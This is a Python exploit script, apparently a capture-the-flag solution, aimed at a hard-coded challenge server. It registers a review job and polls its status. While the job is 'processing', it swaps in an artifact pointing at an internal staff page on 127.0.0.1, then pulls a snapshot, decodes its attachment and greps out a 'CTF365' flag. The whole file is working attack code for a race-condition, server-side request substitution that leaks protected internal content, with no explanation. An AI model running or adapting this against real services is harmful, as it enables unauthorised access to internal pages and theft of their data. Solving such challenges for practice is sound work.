import json, time, sys, base64, re
import urllib.request, urllib.error

B = 'http://89.108.127.99:8099'
TEXT = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:5000/staff/desk'


def req(method, path, body=None):
    data = None
    h = {}
    if body is not None:
        data = json.dumps(body).encode()
        h['Content-Type'] = 'application/json'
    r = urllib.request.Request(B + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


if len(sys.argv) > 2:
    rid = sys.argv[2]
    print('reuse card', rid)
else:
    st, b = req('POST', '/api/reviews', {'reference': 'INC-2610-047', 'url': '/staff/auth?continue=%2Fstaff%2Fdesk'})
    print('register', st, b[:200])
    if st not in (200, 201, 202):
        sys.exit(1)
    rid = json.loads(b)['receipt'].split('/')[-1]
t0 = time.time()
posted = False
last = None
while time.time() - t0 < 150:
    st, b = req('GET', '/api/reviews/' + rid)
    d = json.loads(b)
    s = d.get('status')
    if s != last:
        print(f't={time.time()-t0:5.1f} status={s} artifact={str(d.get("artifact"))[:80]}')
        last = s
    if s == 'processing' and not posted:
        st2, b2 = req('POST', f'/api/reviews/{rid}/artifact', {'text': TEXT})
        print('  artifact POST', st2, b2[:120])
        posted = True
    if s in ('done', 'error'):
        print('FINAL CARD:', json.dumps(d, ensure_ascii=False)[:1200])
        break
    time.sleep(1)
st, b = req('GET', '/api/snapshots/RCP-2610-047')
d = json.loads(b)
att = d.get('attachment', {})
content = base64.b64decode(att.get('content', ''))
print('SNAPSHOT attachment:', content[:400])
print('signature:', d.get('header', {}).get('signature'))
for m in re.findall(rb'CTF365\{[^}]{1,200}\}', b + content):
    print('FLAG:', m.decode())
print('DONE')
